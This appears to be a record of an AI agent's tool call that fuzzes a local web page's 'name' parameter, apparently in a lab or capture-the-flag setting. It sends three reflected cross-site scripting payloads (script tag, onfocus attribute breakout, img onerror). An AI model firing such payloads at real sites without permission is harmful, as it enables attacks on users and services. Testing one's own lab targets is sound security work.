# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":2048,"query":{"name":"{{params(p)}}"},"timeout":10,"url":"http://127.0.0.1:32958/page","variables":{"p":["\"\u003e\u003cscript\u003ealert('XSS')\u003c/script\u003e","\" autofocus onfocus=\"alert('XSS')","\"\u003e\u003cimg src=x onerror=alert('XSS')\u003e"]}},"identifier":"xss_payload_trials"}
```

